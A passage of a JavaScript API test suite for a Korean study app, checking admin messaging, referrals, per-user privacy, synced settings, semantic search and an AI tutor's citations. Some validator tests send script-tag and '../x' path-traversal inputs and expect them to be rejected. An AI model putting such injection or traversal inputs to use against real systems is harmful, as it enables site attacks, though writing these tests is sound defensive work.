    r = await call("r", "GET", "/features"); ok(r.data.trial_until === d1(`SELECT trial_until FROM users WHERE id = '${rid}'`)[0].trial_until && r.data.open.includes("news"), "time: trial opens every feature");
    // 관리자 메시지: 글이 없던 회원 문의방에 관리자가 먼저 쓰기 · 단체 메시지는 회원마다 자기 문의방에 따로 (관리자 · 대신 들어간 세션은 못 보냄)
    {
      const hid = idOf(H), gid = idOf(G);
      await call("f", "POST", "/auth/login", { username: REF, password: "password1" });
      r = await call("h", "GET", `/room?room=help:${refId}`); ok(r.status === 200 && r.data.messages.length === 0 && r.data.people?.[refId]?.username === REF, "admin msg: admin opens a help room with no messages (people included)");
      r = await call("h", "POST", "/room", { room: "help:" + refId, body: "안녕하세요, 관리자예요" }); ok(r.status === 201 && r.data.message.user_id === hid, "admin msg: admin posts first in any help room as themselves");
      r = await call("h", "GET", "/room/help"); ok(r.data.rooms.some((x) => x.room === "help:" + refId), "admin msg: help room now in admin's 문의 list");
      r = await call("f", "GET", "/room/unread"); ok(r.data.rooms["help:" + refId] >= 1, "admin msg: user sees unread in their help room");
      r = await call("r", "POST", "/admin/message", { text: "x" }); ok(r.status === 403, "admin msg: non-admin POST /admin/message → 403");
      r = await call("h", "POST", "/admin/message", { text: "   " }); ok(r.status === 400, "admin msg: empty text → 400");
      r = await call("h", "POST", "/admin/message", { text: "가".repeat(2001) }); ok(r.status === 400, "admin msg: over 2000 chars → 400");
      r = await call("h", "POST", "/admin/message", { text: "x", ids: "all" }); ok(r.status === 400, "admin msg: bad ids → 400");
      const text = "단체 공지 " + tag;
      r = await call("h", "POST", "/admin/message", { text, ids: [rid, refId, gid] }); ok(r.status === 201 && r.data.sent === 2, `admin msg: broadcast to the chosen ids skips admins (sent ${r.data?.sent})`);
      ok([rid, refId].every((id) => d1(`SELECT user_id FROM room_messages WHERE room = 'help:${id}' AND body = '${text}' AND kind = 'text'`)[0]?.user_id === hid), "admin msg: each target's help room has the admin-authored message (D1)");
      ok(!d1(`SELECT 1 FROM room_messages WHERE room = 'help:${gid}' AND body = '${text}'`).length, "admin msg: no copy in an admin's help room");
      r = await call("r", "GET", `/room?room=help:${rid}`); ok(r.status === 200 && r.data.messages.some((m) => m.body === text && m.user_id === hid) && r.data.people?.[hid]?.username === H, "admin msg: user reads it in their own help room (admin's name)");
      r = await call("r", "GET", `/room?room=help:${refId}`); ok(r.status === 403, "admin msg: another user can't read someone else's help room");
      r = await call("r", "POST", "/room", { room: "help:" + refId, body: "엿보기" }); ok(r.status === 403, "admin msg: another user can't post in someone else's help room");
      r = await call("g", "GET", `/room?room=help:${refId}`); ok(r.status === 200 && r.data.messages.some((m) => m.body === text), "admin msg: the other admin sees it too");
      await call("hi", "POST", "/auth/login", { username: H, password: "password1" });
      await call("hi", "POST", `/admin/users/${rid}/impersonate`);
      r = await call("hi", "POST", "/admin/message", { text: "x", ids: [rid] }); ok(r.status === 403, "admin msg: not while impersonating → 403");
      r = await call("hi", "GET", `/room?room=help:${refId}`); ok(r.status === 403, "admin msg: impersonated session can't read other help rooms");
    }
    // 추천
    r = await call("x", "POST", "/auth/signup", { username: NEW, password: "password1", referrer: NEW }); ok(r.status === 400, "referral: not yourself");
    r = await call("x", "POST", "/auth/signup", { username: NEW, password: "password1", referrer: "t_h" }); ok(r.status === 400, "referral: unknown id rejected");
    r = await call("x", "POST", "/auth/signup", { username: NEW, password: "password1", referrer: REF }); ok(r.status === 201, "referral: signup with friend id");
    const nid = idOf(NEW);
    ok(d1(`SELECT referred_by FROM users WHERE id = '${nid}'`)[0].referred_by === refId, "referral: referred_by stored (D1)");
    await call("h", "POST", `/admin/users/${nid}/approve`);
    ok(!d1(`SELECT trial_until FROM users WHERE id = '${refId}'`)[0].trial_until, "referral: no bonus until both admins approve");
    r = await call("g", "POST", `/admin/users/${nid}/approve`); ok(r.data.active === true, "referral: account active after both admins");
    ok(Math.abs(d1(`SELECT trial_until FROM users WHERE id = '${refId}'`)[0].trial_until - Date.now() - 24 * 3600e3) < 120e3, "referral: referrer trial +24h");
    ok(/님이 SWx2 에 가입했어요 · 고마워요! 모든 Dock 체험 24시간이 추가됐어요/.test(d1(`SELECT body FROM room_messages WHERE room = 'help:${refId}' ORDER BY created_at DESC LIMIT 1`)[0]?.body || ""), "referral: thank-you message in referrer's help room");
    r = await call("h", "GET", "/admin/users"); ok(r.data.users.find((u) => u.id === nid)?.referrer === REF, "referral: admin list shows referrer");
  } finally {
    if (admins0.length) d1(`UPDATE users SET role = 'admin' WHERE id IN (${admins0.map((i) => `'${i}'`).join(",")})`);
    d1(`DELETE FROM users WHERE username IN ('${H}', '${G}', '${R}', '${REF}', '${NEW}')`);
  }
});
r = await call("x", "GET", "/me"); ok(r.status === 401, "anon rejected");
r = await fetch(BASE + "/api/plans", { method: "POST", headers: { cookie: jar.a, "content-type": "application/json" }, body: "{}" });
ok(r.status === 403, "csrf header required");

r = await call("a", "POST", "/plans", { scope: "day", period: "D:2026-09-28", text: "영단어 50개", start: "08:00", mins: 60 });
ok(r.status === 201, "create day plan"); const pid = r.data.plan.id;
r = await call("a", "POST", "/plans", { scope: "day", period: r.data.plan.period, text: "우선순위 할 일", priority: "xhigh" }); ok(r.status === 201 && r.data.plan.priority === "xhigh", "plan priority: create xhigh");
{ const ppid = r.data.plan.id;
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: "max" }); ok(r.status === 200 && r.data.plan.priority === "max", "plan priority: update to max");
  r = await call("a", "PATCH", "/plans/" + ppid, { priority: "urgent" }); ok(r.status === 400, "plan priority: unknown value → 400");
  // 쉽게 읽기: 다 읽으면 1일 뒤 복습 · 절반 이상 맞히면 다음 간격 · 못 맞히면 내일 다시
  r = await call("a", "GET", "/papers/easy"); ok(r.status === 200 && Array.isArray(r.data.items) && r.data.items.length === 0, "easy: empty state");
  r = await call("a", "PUT", "/papers/easy/read", { paper: "cmx", recall: 3, total: 5 });
  { const it = r.data.items?.find((x) => x.paper === "cmx"); ok(r.status === 200 && it?.stage === 1 && it.recall === 3 && it.due_day > r.data.today, "easy: read → stage 1, due tomorrow"); }
  r = await call("a", "PUT", "/papers/easy/read", { paper: "nope" }); ok(r.status === 400, "easy: unknown paper → 400");
  // 형광펜 · 메모: 만들기 → 내 것만 보임 → 색 · 메모 고치기 → 지우기
  r = await call("a", "POST", "/papers/marks", { paper: "cmx", sec: "glance", quote: "두 종류 정보를 섞는다", prefix: "는 ", suffix: ". 그래서", color: "green" });
  ok(r.status === 201 && r.data.mark?.color === "green" && r.data.mark.memo === "", "marks: create"); const mkid = r.data.mark?.id;
  r = await call("a", "POST", "/papers/marks", { paper: "cmx", sec: "glance", quote: "x", color: "purple" }); ok(r.status === 400, "marks: unknown color → 400");
  r = await call("a", "POST", "/papers/marks", { paper: "cmx", sec: "glance", quote: "   " }); ok(r.status === 400, "marks: empty quote → 400");
  r = await call("a", "GET", "/papers/marks?paper=cmx"); ok(r.status === 200 && r.data.marks.length === 1 && r.data.marks[0].id === mkid, "marks: list mine");
  r = await call("b", "GET", "/papers/marks?paper=cmx"); ok(r.status === 200 && r.data.marks.length === 0, "marks: private to me");
  r = await call("a", "GET", "/papers/marks?paper=cmx&mode=easy"); ok(r.status === 200 && r.data.marks.length === 0, "marks: easy mode separate");
  r = await call("a", "PATCH", "/papers/marks/" + mkid, { color: "rose", memo: "  왜 중요한지  " }); ok(r.status === 200 && r.data.mark.color === "rose" && r.data.mark.memo === "왜 중요한지", "marks: update color + memo");
  r = await call("b", "PATCH", "/papers/marks/" + mkid, { memo: "남의 것" }); ok(r.status === 404, "marks: others can't edit");
  r = await call("b", "DELETE", "/papers/marks/" + mkid); ok(r.status === 404, "marks: others can't delete");
  r = await call("a", "DELETE", "/papers/marks/" + mkid); ok(r.status === 200, "marks: delete");
  r = await call("a", "GET", "/papers/marks?paper=cmx"); ok(r.data.marks.length === 0, "marks: gone");
  r = await call("a", "PUT", "/papers/easy/review", { results: [{ paper: "cmx", correct: 2, total: 2 }] });
  { const it = r.data.items?.find((x) => x.paper === "cmx"); ok(r.status === 200 && it?.stage === 2 && it.reviews === 1, "easy: review pass → stage 2"); }
  r = await call("a", "PUT", "/papers/easy/review", { results: [{ paper: "cmx", correct: 0, total: 2 }] });
  { const it = r.data.items?.find((x) => x.paper === "cmx"); ok(it?.stage === 2 && it.reviews === 2, "easy: review fail keeps stage"); }
  r = await call("b", "GET", "/papers/easy"); ok(r.status === 200 && !r.data.items.some((x) => x.paper === "cmx"), "easy: private per user");
  r = await call("a", "PUT", "/papers/easy/review", { results: "x" }); ok(r.status === 400, "easy: bad results → 400");
  // AI 공부책: 장 단위 읽음 → 복습 → 실습 체크 (책 · 장 id 는 public/books/index.json 에 있어야 해요)
  // Dock 순서 · 숨긴 친구 페이지: 계정에 저장, 본인만, 모양이 틀리면 400
  r = await call("a", "PATCH", "/me", { dock_order: ["nav:room", "nav:home", "page:abc-123"] }); ok(r.status === 200 && r.data.user.dock_order.join() === "nav:room,nav:home,page:abc-123", "dock: save order");
  r = await call("a", "GET", "/me"); ok(r.data.user.dock_order[0] === "nav:room", "dock: /me shows order");
  r = await call("a", "PATCH", "/me", { dock_order: ["x:<script>"] }); ok(r.status === 400, "dock: bad key → 400");
  r = await call("a", "PATCH", "/me", { hidden_pages: ["pg-1", "pg-1", "pg-2"] }); ok(r.status === 200 && r.data.user.hidden_pages.join() === "pg-1,pg-2", "hidden pages: save (dedupe)");
  r = await call("a", "PATCH", "/me", { hidden_pages: "pg-1" }); ok(r.status === 400, "hidden pages: not array → 400");
  r = await call("a", "PATCH", "/me", { bio: "순서 유지 검사" }); ok(r.data.user.dock_order[0] === "nav:room" && r.data.user.hidden_pages.length === 2, "dock: other edits keep order + hidden");
  r = await call("b", "GET", "/me"); ok(!r.data.user.dock_order.length && !r.data.user.hidden_pages.length, "dock: per user");
  r = await call("a", "GET", "/users"); ok(r.data.users.every((u) => u.dock_order === undefined && u.hidden_pages === undefined), "dock: not exposed to friends");
  r = await call("a", "PATCH", "/me", { dock_order: null, hidden_pages: [] }); ok(r.status === 200 && !r.data.user.dock_order.length, "dock: reset");
  // Dock 폴더: { id: { name, items } } + dock_order 의 folder:<id>
  r = await call("a", "PATCH", "/me", { dock_order: ["folder:f1", "nav:home"], dock_folders: { f1: { name: " 공부  폴더 ", items: ["nav:room", "page:abc-123"] } } }); ok(r.status === 200 && r.data.user.dock_folders.f1?.name === "공부 폴더" && r.data.user.dock_folders.f1.items.length === 2 && r.data.user.dock_order[0] === "folder:f1", "dock folders: save");
  r = await call("a", "PATCH", "/me", { bio: "폴더 유지 검사" }); ok(r.data.user.dock_folders.f1?.items[0] === "nav:room", "dock folders: other edits keep folders");
  for (const [bad, why] of [[{ F1: { name: "a", items: ["nav:home"] } }, "bad id"], [{ f1: { name: "", items: ["nav:home"] } }, "empty name"], [{ f1: { name: "가".repeat(21), items: ["nav:home"] } }, "long name"], [{ f1: { name: "a", items: ["x:<b>"] } }, "bad key"], [{ f1: { name: "a", items: [] } }, "empty items"], [{ f1: { name: "a", items: Array.from({ length: 31 }, (_, i) => "page:p" + i) } }, "31 items"], [Object.fromEntries(Array.from({ length: 21 }, (_, i) => ["f" + i, { name: "a", items: ["page:q" + i] }])), "21 folders"], [{ f1: { name: "a", items: ["nav:home"] }, f2: { name: "b", items: ["nav:home"] } }, "same key twice"], [["nav:home"], "array"]]) {
    r = await call("a", "PATCH", "/me", { dock_folders: bad }); ok(r.status === 400, `dock folders: ${why} → 400`);
  }
  r = await call("a", "PATCH", "/me", { dock_order: null, dock_folders: null }); ok(r.status === 200 && !Object.keys(r.data.user.dock_folders).length, "dock folders: reset");
  r = await call("a", "PATCH", "/me", { graph_prefs: { basis: "tier", node: 1.5 } }); ok(r.status === 200 && r.data.user.graph_prefs.basis === "tier", "graph prefs: save");
  r = await call("a", "PATCH", "/me", { graph_prefs: [1, 2] }); ok(r.status === 400, "graph prefs: array → 400");
  r = await call("a", "PATCH", "/me", { graph_prefs: { big: "x".repeat(5000) } }); ok(r.status === 400, "graph prefs: too big → 400");
  r = await call("a", "PATCH", "/me", { graph_prefs: null }); ok(r.status === 200 && r.data.user.graph_prefs === null, "graph prefs: reset");
  // 내 AI 모델: 계정에 저장 → /me · /ai/my-model 에 보이고, 모르는 id 는 400, "" 이면 자동으로
  r = await call("a", "GET", "/ai/models"); ok(r.status === 200 && r.data.models.some((m) => m.id === "groq" && Array.isArray(m.chain) && m.chain.length), "ai model: list has chains");
  r = await call("a", "PATCH", "/me", { ai_model: "groq" }); ok(r.status === 200 && r.data.user.ai_model === "groq", "ai model: set groq");
  r = await call("a", "GET", "/me"); ok(r.data.user.ai_model === "groq", "ai model: /me shows it");
  r = await call("a", "GET", "/ai/my-model"); ok(r.status === 200 && r.data.model === "groq" && r.data.label === "Groq GPT-OSS", "ai model: my-model label");
  r = await call("a", "PATCH", "/me", { ai_model: "gpt-9" }); ok(r.status === 400, "ai model: unknown id → 400");
  r = await call("a", "PATCH", "/me", { display_name: r.data?.user?.display_name || "테스트A" }); r = await call("a", "GET", "/me"); ok(r.data.user.ai_model === "groq", "ai model: other profile edits keep it");
  r = await call("b", "GET", "/me"); ok(!r.data.user.ai_model, "ai model: per user");
  r = await call("a", "PATCH", "/me", { ai_model: "" }); ok(r.status === 200 && r.data.user.ai_model === null, "ai model: clear → auto");
  r = await call("a", "GET", "/books/state"); ok(r.status === 200 && Array.isArray(r.data.items) && Array.isArray(r.data.tasks), "books: state");
  r = await call("a", "PUT", "/books/read", { book: "big", chapter: "question", recall: 3, total: 4 });
  { const it = r.data.items?.find((x) => x.book === "big" && x.chapter === "question"); ok(r.status === 200 && it?.stage === 1 && it.recall === 3 && it.due_day > r.data.today, "books: read → stage 1, due tomorrow"); }
  r = await call("a", "PUT", "/books/read", { book: "big", chapter: "nope" }); ok(r.status === 400, "books: unknown chapter → 400");
  r = await call("a", "PUT", "/books/review", { results: [{ book: "big", chapter: "question", correct: 2, total: 3 }] });
  { const it = r.data.items?.find((x) => x.chapter === "question"); ok(r.status === 200 && it?.stage === 2 && it.reviews === 1, "books: review pass → stage 2"); }
  r = await call("a", "PUT", "/books/review", { results: [{ book: "big", chapter: "question", correct: 1, total: 3 }] });
  { const it = r.data.items?.find((x) => x.chapter === "question"); ok(it?.stage === 2 && it.reviews === 2, "books: review fail keeps stage"); }
  r = await call("a", "PUT", "/books/task", { task: "big/data-tokens/1" }); ok(r.status === 200 && r.data.tasks.includes("big/data-tokens/1"), "books: task done");
  r = await call("a", "PUT", "/books/task", { task: "big/data-tokens/1", done: false }); ok(r.status === 200 && !r.data.tasks.includes("big/data-tokens/1"), "books: task undone");
  r = await call("a", "PUT", "/books/task", { task: "../x" }); ok(r.status === 400, "books: bad task → 400");
  r = await call("b", "GET", "/books/state"); ok(r.status === 200 && !r.data.items.some((x) => x.book === "big"), "books: private per user");
  // CIM (#/cim): 사람별 저장 (user_app_state) — 통째로 쓰고, 다른 기기가 먼저 썼으면 409 + 서버 값 (화면이 합쳐서 다시 보내요)
  r = await call("a", "GET", "/apps/cim/state"); ok(r.status === 200 && r.data.data === null && r.data.updated_at === 0, "cim: empty state");
  r = await call("a", "PUT", "/apps/cim/state", { data: { v: 2, ans: { "s3c6-13-0": [1, 0, 1] } }, at: 0 }); const cimAt = r.data.updated_at; ok(r.status === 200 && cimAt > 0, "cim: first save");
  r = await call("a", "GET", "/apps/cim/state"); ok(r.status === 200 && r.data.data.ans["s3c6-13-0"][0] === 1 && r.data.updated_at === cimAt, "cim: state round-trips");
  r = await call("a", "PUT", "/apps/cim/state", { data: { v: 2 }, at: 0 }); ok(r.status === 409 && r.data.updated_at === cimAt && r.data.data.ans["s3c6-13-0"], "cim: stale write → 409 with the server copy");
  r = await call("a", "PUT", "/apps/cim/state", { data: { v: 2, ans: { "s3c6-13-0": [1, 1, 0] } }, at: cimAt }); ok(r.status === 200 && r.data.updated_at > cimAt, "cim: write on the latest copy");
  r = await call("a", "PUT", "/apps/cim/state", { data: [1], at: 0 }); ok(r.status === 400, "cim: data must be an object");
  r = await call("a", "PUT", "/apps/cim/state", { data: { big: "x".repeat(600_001) }, at: 0 }); ok(r.status === 413, "cim: too big → 413");
  r = await call("a", "GET", "/apps/nope/state"); ok(r.status === 404, "cim: unknown app → 404");
  r = await call("b", "GET", "/apps/cim/state"); ok(r.status === 200 && r.data.data === null, "cim: private per user");
  // 화면 꾸미기 (/apps/ui/state, js/theme.js): 잠금 없이 누구나 · 로그인 필요 · 4KB 까지 · 사람별 · 409 면 서버 값
  r = await call("anon", "GET", "/apps/ui/state"); ok(r.status === 401, "ui: logged out → 401");
  r = await call("anon", "PUT", "/apps/ui/state", { data: { theme: "light" }, at: 0 }); ok(r.status === 401, "ui: logged-out write → 401");
  r = await call("a", "PUT", "/apps/ui/state", { data: { theme: "auto", wall: "sage", accent: "blue", glass: "clear", solid: true }, at: 0 }); const uiAt = r.data?.updated_at; ok(r.status === 200 && uiAt > 0, "ui: first save");
  r = await call("a", "GET", "/apps/ui/state"); ok(r.status === 200 && r.data.data.wall === "sage" && r.data.data.accent === "blue" && r.data.updated_at === uiAt, "ui: state round-trips");
  r = await call("a", "PUT", "/apps/ui/state", { data: { theme: "dark" }, at: 0 }); ok(r.status === 409 && r.data.updated_at === uiAt && r.data.data.wall === "sage", "ui: stale write → 409 with the server copy");
  r = await call("a", "PUT", "/apps/ui/state", { data: { big: "x".repeat(4_001) }, at: uiAt }); ok(r.status === 413, "ui: over 4 KB → 413");
  r = await call("b", "GET", "/apps/ui/state"); ok(r.status === 200 && r.data.data === null && r.data.updated_at === 0, "ui: private per user");
  r = await call("b", "PUT", "/apps/ui/state", { data: { accent: "pink" }, at: 0 }); ok(r.status === 200, "ui: b saves its own");
  r = await call("a", "GET", "/apps/ui/state"); ok(r.data?.data?.accent === "blue" && r.data.updated_at === uiAt, "ui: b's save leaves a's copy alone");
  // 설정 (/apps/prefs/state, js/prefs.js): 공부 분량 · 읽기 속도 · 웹 먼저 찾기 — 계정에 한 덩어리 · 로그인 필요 · 4KB · 사람별 · 409 면 서버 값
  r = await call("anon", "GET", "/apps/prefs/state"); ok(r.status === 401, "prefs: logged out → 401");
  r = await call("a", "PUT", "/apps/prefs/state", { data: { mba_min: 60, dev_min: 30, en_rate: 0.8, focus_min: 35, ai_web: true }, at: 0 }); const prAt = r.data?.updated_at; ok(r.status === 200 && prAt > 0, `prefs: first save (${r.status})`);
  r = await call("a", "GET", "/apps/prefs/state"); ok(r.status === 200 && r.data.data?.mba_min === 60 && r.data.data.ai_web === true && r.data.updated_at === prAt, "prefs: round-trips");
  r = await call("a", "PUT", "/apps/prefs/state", { data: { mba_min: 120 }, at: 0 }); ok(r.status === 409 && r.data.data?.mba_min === 60, "prefs: stale write → 409 with the server copy");
  r = await call("a", "PUT", "/apps/prefs/state", { data: { big: "x".repeat(4_001) }, at: prAt }); ok(r.status === 413, "prefs: over 4 KB → 413");
  r = await call("b", "GET", "/apps/prefs/state"); ok(r.status === 200 && r.data.data === null, "prefs: private per user");
  // CIM AI 튜터 (POST /apps/cim/ask): 질문이 없으면 400 (AI 를 부르기 전에 막아요)
  r = await call("a", "POST", "/apps/cim/ask", { messages: [], context: { kind: "card", title: "검사" } }); ok(r.status === 400, "cim ask: empty question → 400");
  // ---------- 뜻으로 찾기 (GET /search/semantic) · 근거 달린 튜터 (src/rag.js · migrations/0067) ----------
  {
    const { terms, chunkNote, cimRows, cimHref, checkCites } = await import("../src/lib/rag-text.js"); // 바깥 의존 없는 글 다루기만 (rag.js 는 워커 전용)
    ok(JSON.stringify(terms("국세기본법에서 기한은 공휴일이면")) === JSON.stringify(["국세기본법", "기한", "공휴일이면"]) && terms("a b").length === 0, "rag: query terms split on spaces, trailing particles stripped, <2 chars dropped");
    const ch = chunkNote("긴 노트", "# 가\n" + "첫 문단입니다. ".repeat(40) + "\n\n## 나\n둘째 절 내용\n\n![](x.png) [[링크 노트|별칭]]");
    ok(ch.length >= 2 && ch[0].path === "긴 노트 > 가" && ch.some((c) => c.path === "긴 노트 > 가 > 나" && /별칭/.test(c.text) && !/x\.png/.test(c.text)) && ch.every((c) => c.text.length <= 1400), "rag: notes chunked by heading path (≤1400 chars, images dropped, wikilink label kept)");
    ok(chunkNote("빈 노트", "").length === 1, "rag: empty note still gets one title chunk");
    const rows = cimRows({ s: 1, c: 1, t: "장", sec: [{ t: "절", p: [{ n: 3, t: "카드", b: "▶ 핵심포인트 해설 · 카드\n본문", q: [{ q: "문제?", o: ["가", "나"], a: 0, x: "해설" }, { k: "s1c1-9-0", q: "옮긴 문제", o: [], a: 0 }] }] }] });
    ok(rows[0].id === "cim:s1c1-3" && rows[0].text === "본문" && rows[0].path === "CIM > 1과목 1장 장 > 절 > 카드" && rows[1].id === "cimq:s1c1-3-0" && rows[2].id === "cimq:s1c1-9-0" && rows[2].source_id === "s1c1-3" && cimHref("s3c10-12") === "#/cim/study/s3c10/12", "rag: CIM card = one chunk (boilerplate stripped) · question ids match data.js (q.k kept) · card href");
    const cc = checkCites("세율은 0.05%예요 [1]. 지어낸 번호 [7]. 둘 다 [1, 2].", 2);
    ok(cc.text === "세율은 0.05%예요 [1]. 지어낸 번호. 둘 다 [1][2]." && [...cc.used].join() === "1,2", "cim ask: citations outside the source list are dropped, lists normalized");
    r = await call("anon", "GET", "/search/semantic?q=x"); ok(r.status === 401, "semantic search: login required");
    r = await call("a", "GET", "/search/semantic?q=" + encodeURIComponent("   ")); ok(r.status === 400, "semantic search: empty query → 400");
    r = await call("b", "GET", "/rag/status"); ok(r.status === 403, "rag admin API: members get 403");
    const secret = "zq" + tag + "비밀노트";
    r = await call("a", "POST", "/notes", { title: "듀레이션 메모 " + tag, body: `${secret} 채권 가격이 금리에 얼마나 민감한지 나타내요.` });
    const sNote = r.data?.note?.id;
    let seen = null;
    for (let i = 0; i < 20 && !seen; i++) { await new Promise((res) => setTimeout(res, 300)); r = await call("a", "GET", "/search/semantic?q=" + encodeURIComponent(secret)); seen = r.data?.results?.find((x) => x.id === sNote); }
    ok(seen && seen.type === "note" && seen.href === "#/notes/" + sNote && seen.via.includes("fts"), "semantic search: my new note is found right after saving (D1 FTS, before vectors arrive)");
    r = await call("b", "GET", "/search/semantic?q=" + encodeURIComponent(secret)); ok(r.status === 200 && !r.data.results.some((x) => x.id === sNote), "semantic search: user B never sees user A's note");
    r = await call("b", "GET", "/search/semantic?q=" + encodeURIComponent("채권 가격 금리 민감 듀레이션 " + tag)); ok(r.status === 200 && !r.data.results.some((x) => x.type === "note" && x.id === sNote), "semantic search: isolation holds for meaning-style queries too");
    const aId = (await call("a", "GET", "/me")).data.user.id;
    const ck = d1(`SELECT user_id, source_type FROM chunks WHERE source_id = '${sNote}'`);
    ok(ck.length >= 1 && ck.every((c) => c.source_type === "note" && c.user_id === aId), "rag: note chunks stored in D1 with the owner's user_id");
    r = await call("a", "DELETE", "/notes/" + sNote);
    let left = 1;
    for (let i = 0; i < 20 && left; i++) { await new Promise((res) => setTimeout(res, 300)); left = d1(`SELECT COUNT(*) n FROM chunks WHERE source_id = '${sNote}'`)[0].n; }
    ok(left === 0, "rag: deleting a note removes its chunks (vectors go to rag_tomb)");
    // 근거 달린 튜터: 지금 카드(key)는 언제나 [1], 근거 칩 주소는 카드 화면으로
    r = await call("a", "POST", "/apps/cim/ask?stream=0", { messages: [{ role: "user", content: "기한이 공휴일이면 언제까지예요?" }], context: { kind: "card", key: "s1c1-1", chapter: "1과목 1장", title: "기간과 기한 및 서류의 송달" } });
    ok(r.status === 200 && Array.isArray(r.data.sources) && r.data.sources[0]?.n === 1 && r.data.sources[0].href === "#/cim/study/s1c1/1" && r.data.sources.every((x) => !("text" in x)) && typeof r.data.text === "string", `cim ask: returns numbered sources with hrefs (${r.status} · ${r.data?.sources?.length} sources · cited ${r.data?.sources?.filter((x) => x.cited).length})`);
  }
  // ---------- 관계 종류 · decide() (src/onto.js · src/decide.js · migrations/0068) ----------
  {
    const D = await import("../src/decide.js");
    const V = await import("../src/lib/onto-vocab.js");
    const Q = D.normalizeQuestions({ x: { type: "choice", instructions: "?", criteria: { a: "A", b: "B" } } });
    ok(Object.keys(Q.x.criteria).join() === "a,b,unknown", "decide: choice questions always get 'unknown'");
    let threw = false; try { D.normalizeQuestions({ x: { type: "nope" } }); } catch { threw = true; } ok(threw, "decide: unknown question type is rejected");
    const protos = { a: [1, 0, 0], b: [0, 1, 0] };
    const p1 = D.protoProbs([0.9, 0.1, 0], protos), p2 = D.protoProbs([0.9, 0.1, 0], protos);
    ok(JSON.stringify(p1) === JSON.stringify(p2) && p1.choice === "a" && "unknown" in p1.probabilities && p1.confidence > 0.5, `decide embed-proto: deterministic, picks nearest prototype, unknown in probabilities (conf ${p1.confidence})`);
    ok(D.protoProbs([0, 0, 1], protos).choice === "unknown", "decide embed-proto: far from every prototype → unknown");
    // 개인 자료(private) 길: Groq 만. 키가 없으면 아무 데도 보내지 않고 unknown
    const realFetch = globalThis.fetch, hits = [];
    globalThis.fetch = async (u, o) => { hits.push(String(u)); if (String(u).includes("api.groq.com")) { const k = hits.filter((h) => h.includes("groq")).length; return new Response(JSON.stringify({ choices: [{ message: { content: JSON.stringify({ answers: { x: { answer: k === 3 ? "b" : "a", why: "근거" } } }) } }], usage: { total_tokens: 10 } }), { status: 200, headers: { "content-type": "application/json" } }); } return new Response("{}", { status: 500 }); };
    const qx = { x: { type: "choice", instructions: "?", criteria: { a: "A", b: "B" } } };
    try {
      let d = await D.decide({}, { state: "비밀 노트", questions: qx, engine: "llm" });
      ok(d.answers.x.choice === "unknown" && d.answers.x.confidence === 0 && hits.length === 0, "decide private: no Groq key → unknown, nothing sent anywhere");
      d = await D.decide({ GROQ_API_KEY: "k", GEMINI_API_KEY: "g" }, { state: "비밀 노트", questions: qx, engine: "llm" });
      ok(hits.length === 3 && hits.every((h) => h.includes("api.groq.com")) && d.answers.x.choice === "a" && Math.abs(d.answers.x.confidence - 0.667) < 0.01 && d.answers.x.probabilities.unknown === 0, `decide private: 3 Groq samples only → vote share confidence (${d.answers.x.confidence})`);
      hits.length = 0;
      d = await D.decide({ JEV_API_KEY: "j", DECIDE_SHADOW: "laya", LAYA_URL: "http://laya" }, { state: "비밀 노트", questions: qx, engine: "jev" });
      ok(d.answers.x.choice === "unknown" && !hits.some((h) => h.includes("typesafe") || h.includes("laya")), "decide private: Jev/Laya (main or shadow) never get private text without DECIDE_EXT_PRIVATE=1");
      d = await D.decide({}, { questions: qx, engine: "jev" });
      ok(d.answers.x.choice === "unknown" && hits.length === 0, "decide: Jev engine without JEV_API_KEY → unknown");
    } finally { globalThis.fetch = realFetch; }
    ok(JSON.stringify(V.readRelChoice("example_of_inv")) === JSON.stringify({ rel: "example_of", swap: true }) && V.readRelChoice("none") === null && V.readRelChoice("unknown") === null && V.outcomeLabel("x", "y", "y", "x", "part_of") === "part_of_inv" && V.outcomeLabel("x", "y", "y", "x", "related") === "related", "onto vocab: _inv choices flip direction · outcome labels follow the asked direction");

    const n1 = (await call("a", "POST", "/notes", { title: "콜옵션 " + tag, body: "정해진 가격(행사가)에 기초자산을 살 수 있는 권리예요. 주가가 행사가보다 오르면 이익이고, 손실은 낸 프리미엄까지예요." })).data.note;
    const n2 = (await call("a", "POST", "/notes", { title: "파생상품 " + tag, body: "가치가 기초자산에서 나오는 상품이에요." })).data.note;
    const n3 = (await call("a", "POST", "/notes", { title: "풋옵션 " + tag, body: "정해진 가격에 팔 수 있는 권리예요.", parent_id: n2.id })).data.note;
    r = await call("a", "PUT", "/rels", { src_id: n1.id, dst_id: n2.id, rel: "example_of" });
    ok(r.status === 200 && r.data.rel.rel === "example_of" && r.data.rel.status === "confirmed" && r.data.prev === null, "rels: set a typed relation on my own notes");
    r = await call("a", "PUT", "/rels", { src_id: n1.id, dst_id: n2.id, rel: "friend_of" }); ok(r.status === 400, "rels: unknown relation → 400");
    r = await call("b", "PUT", "/rels", { src_id: n1.id, dst_id: n2.id, rel: "is_a" }); ok(r.status === 404, "rels: someone else's notes → 404");
    r = await call("a", "PUT", "/rels", { src_id: n2.id, dst_id: n1.id, rel: "is_a" });
    ok(r.status === 200 && r.data.prev?.rel === "example_of" && d1(`SELECT COUNT(*) n FROM note_rel WHERE src_id IN ('${n1.id}','${n2.id}') AND dst_id IN ('${n1.id}','${n2.id}')`)[0].n === 1, "rels: one row per pair, reversing the direction updates it (prev returned for undo)");
    r = await call("a", "PUT", "/rels", { ...r.data.prev, restore: true });
    ok(r.status === 200 && r.data.rel.rel === "example_of" && r.data.rel.src_id === n1.id, "rels: restore puts the previous row back (undo)");
    ok((await call("a", "GET", "/notes/" + n1.id)).data.note.body === "정해진 가격(행사가)에 기초자산을 살 수 있는 권리예요. 주가가 행사가보다 오르면 이익이고, 손실은 낸 프리미엄까지예요.", "rels: setting a relation never changes the note body");
    r = await call("a", "GET", "/graph");
    ok(r.data.rels?.some((x) => x.src_id === n1.id && x.dst_id === n2.id && x.rel === "example_of") && typeof r.data.rel_suggested === "number", "graph: confirmed relations come with the graph (+ inbox count)");
    r = await call("b", "GET", "/graph"); ok(!r.data.rels?.some((x) => x.src_id === n1.id), "graph: other people's relations stay hidden");
    // AI 제안 (제안함): 확정 · 다른 종류 · 거절 — 거절한 쌍은 남아서 다시 제안되지 않아요
    const aId = (await call("a", "GET", "/me")).data.user.id, s1 = "rs1" + tag, s2 = "rs2" + tag, t0 = Date.now();
